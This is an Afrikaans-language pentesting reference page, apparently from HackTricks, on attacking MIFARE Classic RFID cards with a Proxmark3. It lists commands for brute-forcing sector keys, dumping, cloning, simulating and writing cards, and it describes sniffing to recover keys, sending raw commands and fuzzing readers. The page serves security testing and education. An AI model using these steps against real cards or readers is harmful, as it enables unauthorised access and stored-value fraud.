# Proxmark 3

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="attacking-rfid-systems-with-proxmark3"></span>Aanvalle op RFID-stelsels met Proxmark3

Installeer die aktief onderhoude RRG/Iceman Proxmark3-kliënt en ooreenstemmende firmware, en bevestig dan die opdragsintaksis met daardie bouweergawe, aangesien ouer opdragte hieronder dalk verander het.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="attacking-mifare-classic-1kb"></span>Aanvalle op MIFARE Classic 1KB

MIFARE Classic 1K het **16 sektore**, elk met **4 blokke** van **16 grepe**. Vervaardigerblok 0 bevat die UID-/vervaardigerdata en is leesalleen op egte NXP-kaarte; spesiale kloon- of “magic”-kaarte kan moontlik herskryf word.<sup>[[1]](#references)[[2]](#references)</sup>\
Om toegang tot elke sektor te kry, het jy **2 sleutels** (**A** en **B**) nodig, wat in **blok 3 van elke sektor** (sektorvoetskrif) gestoor word. Die sektorvoetskrif stoor ook die **toegangsbisse** wat die **lees- en skryftoestemmings** vir **elke blok** met die 2 sleutels bepaal.\
2 sleutels is nuttig om byvoorbeeld leestoestemming te gee as jy die eerste sleutel ken, en skryftoestemming as jy die tweede een ken.

Verskeie aanvalle kan uitgevoer word

```bash
proxmark3> hf mf #List attacks

proxmark3> hf mf chk *1 ? t ./client/default_keys.dic #Keys bruteforce
proxmark3> hf mf fchk 1 t # Improved keys BF

proxmark3> hf mf rdbl 0 A FFFFFFFFFFFF # Read block 0 with the key
proxmark3> hf mf rdsc 0 A FFFFFFFFFFFF # Read sector 0 with the key

proxmark3> hf mf dump 1 # Dump the information of the card (using creds inside dumpkeys.bin)
proxmark3> hf mf restore # Copy data to a new card
proxmark3> hf mf eload hf-mf-B46F6F79-data # Simulate card using dump
proxmark3> hf mf sim *1 u 8c61b5b4 # Simulate card using memory

proxmark3> hf mf eset 01 000102030405060708090a0b0c0d0e0f # Write those bytes to block 1
proxmark3> hf mf eget 01 # Read block 1
proxmark3> hf mf wrbl 01 B FFFFFFFFFFFF 000102030405060708090a0b0c0d0e0f # Write to the card
```

Die Proxmark3 laat jou toe om ander handelinge uit te voer, soos om ’n **Tag-na-leser-kommunikasie** **af te luister** om sensitiewe data te probeer vind. Op hierdie kaart kan jy eenvoudig die kommunikasie afluister en die gebruikte sleutel bereken, omdat die **kriptografiese bewerkings swak is** ; as jy die gewone teks en syferteks ken, kan jy dit bereken (`mfkey64`-nutsding).<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="mifare-classic-quick-workflow-for-stored-value-abuse"></span>Vinnige MIFARE Classic-werkvloei vir misbruik van gestoorde waarde

Vir die volgorde van sleutelherwinning, balansvergelyking, integriteitsveld en UID-kloning—insluitend die Proxmark3-kliënttranskripsie en beperkings van magic-kaarte—sien [Vanlyn peuterwerk met MIFARE Classic se gestoorde waarde](pentesting-rfid.md#mifare-classic-offline-stored-value-tampering-broken-crypto1).

### <span class="translation-source-anchor" id="raw-commands"></span>Rou opdragte

IoT-stelsels gebruik soms **ongemerkte of niekommersiële etikette**. In hierdie geval kan jy Proxmark3 gebruik om pasgemaakte **rou opdragte na die etikette** te stuur.

```bash
proxmark3> hf search UID : 80 55 4b 6c ATQA : 00 04
SAK : 08 [2]
TYPE : NXP MIFARE CLASSIC 1k | Plus 2k SL1
  proprietary non iso14443-4 card found, RATS not supported
  No chinese magic backdoor command detected
  Prng detection: WEAK
  Valid ISO14443A Tag Found - Quitting Search
```

Met hierdie inligting kan jy probeer om inligting oor die kaart en oor die manier waarop daarmee gekommunikeer word, op te soek. Proxmark3 kan rou opdragte stuur, soos: `hf 14a raw -p -b 7 26`

### <span class="translation-source-anchor" id="scripts"></span>Skripte

Die Proxmark3-sagteware kom met 'n voorafgelaaide lys **outomatiseringskripte** wat jy kan gebruik om eenvoudige take uit te voer. Gebruik die `script list`-opdrag om die volledige lys te kry. Gebruik dan die `script run`-opdrag, gevolg deur die skrip se naam:

```
proxmark3> script run mfkeys
```

Jy kan 'n skrip skep om **etiketlesers te fuzz**; nadat jy die data van 'n **geldige kaart** gekopieer het, skryf jy eenvoudig 'n **Lua-skrip** wat een of meer willekeurige **grepe** **willekeurig verander** en kyk of die **leser ineenstort** met enige iterasie.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Proxmark3-wiki: HF MIFARE](https://github.com/RfidResearchGroup/proxmark3/wiki/HF-Mifare)
- [2] [Proxmark3-wiki: HF Magic-kaarte](https://github.com/RfidResearchGroup/proxmark3/wiki/HF-Magic-cards)
- [3] [NXP se verklaring oor MIFARE Classic Crypto1](https://www.mifare.net/en/products/chip-card-ics/mifare-classic/security-statement-on-crypto1-implementations/)
- [4] [NFC-kaartkwesbaarheiduitbuiting in KioSoft Stored Value (SEC Consult)](https://sec-consult.com/vulnerability-lab/advisory/nfc-card-vulnerability-exploitation-leading-to-free-top-up-kiosoft-payment-solution/)
- [5] [RRG/Iceman Proxmark3 — Linux-installasie](https://github.com/RfidResearchGroup/proxmark3/blob/master/doc/md/Installation_Instructions/Linux-Installation-Instructions.md)

{{#include ../../banners/hacktricks-training.md}}
